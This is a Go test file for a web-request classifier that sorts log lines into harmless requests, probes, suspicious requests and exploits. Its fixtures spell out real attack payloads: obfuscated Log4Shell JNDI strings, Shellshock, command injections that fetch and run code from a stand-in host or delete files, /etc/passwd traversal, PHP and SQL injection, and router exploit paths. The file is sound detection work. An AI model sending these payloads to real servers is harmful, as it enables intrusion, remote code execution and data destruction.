package websig

import (
	"fmt"
	"slices"
	"strings"
	"testing"
)

const browser = "Mozilla/5.0 (X11; Linux x86_64; rv:141.0) Gecko/20100101 Firefox/141.0"

// line turns a target into a request line; one with a method stays as it is.
func line(target string) string {
	if strings.HasPrefix(target, "/") {
		return "GET " + target + " HTTP/1.1"
	}
	return target
}

// Requests that ordinary visitors, their programs and search engines send.
// Flagging one of them can get an innocent address reported.
func TestHarmlessRequests(t *testing.T) {
	for _, target := range []string{
		"/", "/index.html", "/robots.txt", "/login", "/admin", "/blog/my-post?id=3&utm_source=x", "/static/old-logo.png",
		"/.well-known/acme-challenge/abc", "/.well-known/security.txt", "/tmp/report.pdf", "/credentials-policy",
		"/wp-content/uploads/2026/12/photo.png", "/vendor/bootstrap/css/bootstrap.min.css", "/api/users/42", "/c++/index.html",
		"OPTIONS * HTTP/1.1", "CONNECT example.com:443 HTTP/1.1", "GET http://example.com/ HTTP/1.1", "GET /",
		"-", "", "\x16\x03\x01\x02\x00\x01", "SSH-2.0-Go",
		// Typed into a search box.
		"/search?q=union+select+example", "/search?q=mysql+union+select+1,2,3+syntax", "/search?q=a|shoes", "/search?q=dog|cat",
		"/?s=what+is+/etc/passwd", "/?s=/etc/passwd", "/?s=how+to+run+/bin/bash", "/search?q=busybox", "/search?q=curl+http+error",
		"/search?q=curl+http://127.0.0.1:8080+connection+refused", "/search?q=wget+-O+-+http://198.51.100.1/install.sh",
		"/search?q=cd+/tmp+%26%26+wget+https://example.com/file.tar.gz", "/search?q=rm+-rf+/;+what+now",
		"/search?q=base64_decode(", "/search?q=php://input+empty", "/search?q=allow_url_include", "/search?q=call_user_func_array",
		"/search?q=how+to+use+<script+defer>", "/search?q=<script>+tag", "/search?q=%22rock%22+and+%22roll%22", "/search?q=O'Reilly+or+Pearson",
		"/search?q=what+is+$IFS", "/search?q=information_schema.tables", "/search?q=bash+function()+{+:;+}", "/search?q=C:\\Windows",
		// Page titles and addresses passed along by statistics scripts, also
		// by ones whose parameters are not known here.
		"/matomo.php?action_name=What%20is%20%2Fetc%2Fpasswd%3F&idsite=1&rand=529273",
		"/matomo.php?action_name=Path%20traversal%3A%20..%2F..%2F..%2F..%2Fetc%2Fpasswd%20explained&idsite=1",
		"/matomo.php?action_name=SQL%20injection%3A%20'%20OR%201%3D1%20explained&url=https%3A%2F%2Fblog.example%2Fsqli",
		"/hit?pt=MySQL%3A%20UNION%20SELECT%20explained", "/hit?pt=MySQL%20UNION%20SELECT%201%2C2%20explained",
		"/hit?pt=5%20ways%20to%20check%20if%20time.sleep(10)%20works", "/hit?pt=XSS%3A%20%3Cscript%3Ealert(1)%3C%2Fscript%3E",
		"/hit?pt=Fix%3A%20cd%20%2Ftmp%3B%20rm%20-rf%20*", "/hit?pt=How%20to%20remove%20eval(base64_decode(%20malware",
		"/hit?pt=Log4Shell%3A%20what%20%24%7Bjndi%3Aldap%3A%2F%2Fa%2Fb%7D%20does", "/hit?pt=What%20%3C%3Fphp%20system(%20does",
		// Applications.
		"/download.php?file=../files/menu.pdf", "/view?img=../../images/a.png", "/download/..%2Ffiles%2Fmenu.pdf", "/login?return=..%2Fprofile",
		"/index.php?sql_query=SELECT+*+FROM+`users`+WHERE+`id`=1+UNION+SELECT+1", "/table?sort=`id`&order=asc", "/list?fields=title|id&sort=name;id",
		"/w/api.php?action=query&prop=ids|title&titles=A|B", "/odata/Users?$filter=Name+eq+'x'+and+Age+eq+5&$top=3",
		"/index.php?a=1;b=2;id=3;cat=5", "/shop?filter=cat;5", "/explain?cmd=tar+xzvf+archive.tar.gz", "/play?js=$(document).ready()",
		"/page?a=1&&b=2", "/calc?expr=(1+2)*3", "/list?name='x'&other=\"y\"", "/a?tpl=${title}&x=${{a}}",
		"/wp-admin/admin-ajax.php?action=load_more", "/wp-admin/images/spinner.gif", "/wp-admin/load-styles.php?c=1",
		"PROPFIND /files/.DS_Store HTTP/1.1", "PUT /dav/notes.txt~ HTTP/1.1", "/user/repo.git/info/refs?service=git-upload-pack",
		// Simple crawlers and old links.
		"/blog/../style.css", "/../../style.css", "/docs/shell?lang=en", "/shell?lang=en", "/docs/language/swedish-grammar",
		"/shop/apply.cgi", "/forum/board.cgi?cmd=view", "/cgi/setup.cgi?next_file=x",
	} {
		if m := Classify(line(target), browser); m.Kind != None {
			t.Errorf("%q is harmless, but was judged %s %v", target, m.Kind, m.Labels)
		}
	}
	for _, agent := range []string{"", "-", "Mozilla/5.0 zgrab/0.x", "python-requests/2.31", "curl/8.5.0", "Wget/1.21.4", "Hydra-Player/2.1",
		"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "Mozilla/5.0 (compatible; CensysInspect/1.1)"} {
		if m := Classify("GET / HTTP/1.1", agent); m.Kind != None {
			t.Errorf("User-Agent %q was judged %s %v", agent, m.Kind, m.Labels)
		}
	}
}

// Requests that no visitor sends. One is enough for a report.
func TestExploits(t *testing.T) {
	for _, tc := range []struct{ target, agent, labels string }{
		{"/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", "", "path traversal, system file read"},
		{"/icons/.%%32%65/.%%32%65/.%%32%65/etc/passwd", "", "path traversal, system file read"},
		{"/static/%252e%252e/%252e%252e/secret", "", "path traversal"},
		{"/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp", "", "path traversal"},
		{"/static/..\\..\\..\\windows\\win.ini", "", "path traversal, system file read"},
		{"/../../../../x", "", "path traversal"},
		{"/index.php?page=../../../../etc/passwd", "", "path traversal, system file read"},
		{"/index.php?page=....//....//etc/passwd%00.png", "", "path traversal, system file read"},
		{"/view?file=..%2F..%2Fwp-config.php", "", "path traversal"},
		{"/?x=${jndi:ldap://198.51.100.1/a}", "", "Log4Shell"},
		{"/?x=%24%7Bjndi%3Aldap%3A%2F%2Fa%2Fb%7D", "", "Log4Shell"},
		{"/?q=${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://198.51.100.1/a}", "", "Log4Shell"},
		{"/?s=${${lower:j}ndi:${lower:l}${upper:d}a${lower:p}://198.51.100.1/a}", "", "Log4Shell"},
		{"/${jndi:dns://a.example}", "", "Log4Shell"},
		{"/", "${jndi:ldap://198.51.100.1/a}", "Log4Shell"},
		{"/", browser + " ${${env:X:-j}ndi${env:X:-:}rmi://a/b}", "Log4Shell"},
		{"/", "() { :; }; /bin/bash -c 'id'", "Shellshock"},
		{"/ping?ip=127.0.0.1;cat%20/etc/hosts", "", "command injection"},
		{"/ping?ip=127.0.0.1%0Acurl%20http://a.example/x", "", "command injection"},
		{"/ping?ip=$(wget+http://a.example/x)", "", "command injection"},
		{"/ping?ip=1&&wget+-qO-+a.example|sh", "", "command injection"},
		{"/ping?ip=`curl+-s+a.example`", "", "command injection"},
		{"/x?cmd=cd+/tmp;wget+http://198.51.100.1/x;chmod+777+x;./x", "", "command injection"},
		{"/x?cmd=wget${IFS}a.example", "", "command injection"},
		{"/cgi-bin/;cd${IFS}/var/tmp;rm${IFS}-rf${IFS}*;", "", "command injection"},
		{"/language/Swedish${IFS}&&cd${IFS}/tmp;", "", "command injection"},
		{"/shell?cd+/tmp;rm+-rf+*;wget+http://198.51.100.1/x;sh+/tmp/x", "", "command injection, router/IoT exploit"},
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "", "PHP code injection"},
		{"/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=md5", "", "PHP code injection"},
		{"/hello.world?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "", "PHP code injection"},
		{"/index.php?-d+allow_url_include=on+-d+auto_prepend_file=php://input", "", "PHP code injection"},
		{"/index.php?page=php://filter/convert.base64-encode/resource=index", "", "PHP code injection"},
		{"/x.php?a=<?php+system($_GET[1]);?>", "", "PHP code injection"},
		{"/?id=1%20UNION%20SELECT%201,2,3", "", "SQL injection"},
		{"/?id=-1'/**/union/**/all/**/select/**/null,null--", "", "SQL injection"},
		{"/?user=admin'+or+'1'='1", "", "SQL injection"},
		{"/?id=1'+and+1=2--", "", "SQL injection"},
		{"/?id=1')+AND+(SELECT+4+FROM+(SELECT(SLEEP(5)))a)--", "", "SQL injection"},
		{"/?id=1;WAITFOR+DELAY+'0:0:5'--", "", "SQL injection"},
		{"/_ignition/execute-solution", "", "Laravel Ignition RCE"},
		{"/", "sqlmap/1.7.2#stable (https://sqlmap.org)", "attack tool sqlmap"},
		{"/", "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))", "attack tool nuclei"},
		{"/", "Mozilla/5.0 (Hydra)", "attack tool hydra"},
	} {
		m := Classify(line(tc.target), tc.agent)
		if got := strings.Join(m.Labels, ", "); m.Kind != Exploit || got != tc.labels || m.IfRefused || m.Key != "" {
			t.Errorf("%q / %q: %s (%s) %+v, want exploit (%s)", tc.target, tc.agent, m.Kind, got, m, tc.labels)
		}
	}
}

// Router paths are an exploit too, but only if the server has no such page.
func TestRouterPaths(t *testing.T) {
	for _, target := range []string{"/boaform/admin/formLogin", "POST /GponForm/diag_Form?images/ HTTP/1.1", "/HNAP1/", "//HNAP1",
		"/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=ls", "/cgi-bin/luci/;stok=/locale?form=country",
		"GET http://198.51.100.9/goform/set HTTP/1.1"} {
		if m := Classify(line(target), browser); m.Kind != Exploit || !m.IfRefused || !slices.Equal(m.Labels, []string{"router/IoT exploit"}) {
			t.Errorf("%q: %+v", target, m)
		}
	}
}

// What a visitor could send too: only several different ones count.
func TestSuspiciousRequests(t *testing.T) {
	for _, tc := range []struct{ target, labels string }{
		{"/?name=\"><script>alert(1)</script>", "XSS"}, // the victim of a prepared link sends this
		{"/?name=%3Cimg%20src=x%20onerror=alert(1)%3E", "XSS"},
		{"/search?q=1'+union+select+1,2,3", "SQL injection"},
		{"/search?q='+or+1=1--", "SQL injection"},
		{"/?s=/index/\\think\\app/invokefunction", "PHP code injection"},
		{"/search?q=;cat+/etc/hosts", "command injection"},
		{"/view?file=/etc/passwd", "system file read"},
		{"/?url=file:///etc/passwd", "system file read"},
		{"/?url=../../../../etc/passwd", "path traversal, system file read"},
		{"/?page=../../../../../x", "path traversal"},
		{"/?x=${jndi:", "Log4Shell"},
		{"/matomo.php?action_name=1'+OR+1=1:+how+SQL+injection+works&rand=1", "SQL injection"}, // a page's title
	} {
		m := Classify(line(tc.target), browser)
		if got := strings.Join(m.Labels, ", "); m.Kind != Suspect || got != tc.labels || m.IfRefused || m.Key == "" {
			t.Errorf("%q: %+v, want suspicious (%s)", tc.target, m, tc.labels)
		}
	}
	// The same payload is the same request, whatever else changes: a page
	// with such a title sends it along with a random number, on every view.
	a := Classify(line("/matomo.php?action_name=<script>alert(1)</script>+explained&rand=1"), browser)
	b := Classify(line("/matomo.php?action_name=<script>alert(1)</script>+explained&rand=2"), browser)
	c := Classify(line("/matomo.php?action_name=<script>alert(2)</script>+explained&rand=2"), browser)
	if a.Kind != Suspect || a.Key != b.Key || a.Key == c.Key {
		t.Errorf("keys: %q %q %q", a.Key, b.Key, c.Key)
	}
}

func TestProbes(t *testing.T) {
	for _, tc := range []struct{ target, path, key string }{
		{"/.env", "/.env", "/.env"},
		{"/api/.env", "/api/.env", "/api/.env"},
		{"//.git/config", "/.git/config", "/.git/config"},
		{"/%2eenv", "/.env", "/.env"},
		{"/backup.sql", "/backup.sql", "/backup.sql"},
		{"/wp-config.php.bak", "/wp-config.php.bak", "/wp-config.php.bak"},
		{"/server-status", "/server-status", "/server-status"},
		{"/etc/passwd", "/etc/passwd", "/etc/passwd"},
		// Pages of one application are one probe.
		{"/phpMyAdmin/index.php", "/phpmyadmin/index.php", "/phpmyadmin"},
		{"/phpmyadmin/setup.php", "/phpmyadmin/setup.php", "/phpmyadmin"},
		// Old bookmarks and search engines lead to these, so they are one too.
		{"/cgi-bin/old-forum.pl", "/cgi-bin/old-forum.pl", "old links"},
		{"POST /apply.cgi HTTP/1.1", "/apply.cgi", "old links"},
		{"/wp-login.php", "/wp-login.php", "old links"},
		{"/wp-admin/", "/wp-admin/", "old links"},
		{"/xmlrpc.php?rsd", "/xmlrpc.php", "old links"},
		{"/wp-admin/backup.sql", "/wp-admin/backup.sql", "/wp-admin/backup.sql"},
	} {
		m := Classify(line(tc.target), browser)
		if m.Kind != Probe || !m.IfRefused || m.Path != tc.path || m.Key != tc.key || !slices.Equal(m.Labels, []string{tc.path}) {
			t.Errorf("%q: %+v, want a probe of %s, key %s", tc.target, m, tc.path, tc.key)
		}
	}
}

// Nobody visits the decoy, so there one request that looks like an attack is
// enough, and ordinary ones still are not.
func TestDecoyIsStrict(t *testing.T) {
	for _, target := range []string{"/search?q=union+select+example", "/?x=wget+http://a.example/x", "/?name=<script>alert(1)</script>",
		"/boaform/admin/formLogin", "/a?file=../b", "/etc/passwd", "/?cmd=busybox"} {
		if m := ClassifyDecoy(line(target), ""); m.Kind != Exploit || len(m.Labels) == 0 {
			t.Errorf("%q: %+v, want an exploit", target, m)
		}
	}
	for target, kind := range map[string]string{"/": None, "/favicon.ico": None, "/.env": Probe} {
		if m := ClassifyDecoy(line(target), browser); m.Kind != kind {
			t.Errorf("%q: %+v, want %q", target, m, kind)
		}
	}
}

func TestStoredRequests(t *testing.T) {
	if l, ua := SplitDetail(`GET /.env HTTP/1.1\nUser-Agent: Mozilla/5.0 (l9scan/2.0)`); l != "GET /.env HTTP/1.1" || ua != "Mozilla/5.0 (l9scan/2.0)" {
		t.Errorf("%q %q", l, ua)
	}
	if l, ua := SplitDetail(`GET /a\\nb\x22 HTTP/1.0`); l != "GET /a\\nb\" HTTP/1.0" || ua != "" {
		t.Errorf("%q %q", l, ua)
	}
	for _, tc := range []struct{ detail, kind, want string }{
		{`GET /?a=${jndi:ldap://a/b} HTTP/1.1`, Exploit, Exploit},
		{`GET /search?q=union+select+example HTTP/1.1`, Exploit, None}, // stored by an older version
		{`GET /?a=\x22><script>alert(1)</script> HTTP/1.1`, Exploit, Suspect},
		{`GET /wp-admin/admin-ajax.php HTTP/1.1`, Probe, None},
		{`GET /?a=` + strings.Repeat("x", 280) + "…", Exploit, Exploit}, // the reason was cut off
	} {
		if m := Reclassify(tc.detail, tc.kind); m.Kind != tc.want {
			t.Errorf("%q: %+v, want %q", tc.detail, m, tc.want)
		}
	}
}

func TestUnescape(t *testing.T) {
	for in, want := range map[string]string{`a\x22b`: `a"b`, `a\\x22`: `a\x22`, `\"q\"`: `"q"`, `\x5Cthink`: `\think`,
		`a\nb\tc`: "a\nb\tc", `50\% off\`: `50\% off\`, "plain": "plain"} {
		if got := Unescape(in); got != want {
			t.Errorf("Unescape(%q) = %q, want %q", in, got, want)
		}
	}
}

func BenchmarkClassify(b *testing.B) {
	for i, target := range []string{"/assets/app.js?v=12", "/matomo.php?action_name=A%20title&idsite=1&rand=5&url=https%3A%2F%2Fexample.com%2Fx&_id=1&res=1x1",
		"/?" + strings.Repeat("a=%24%7B;", 400)} {
		b.Run(fmt.Sprint(i), func(b *testing.B) {
			for b.Loop() {
				Classify(line(target), browser)
			}
		})
	}
}
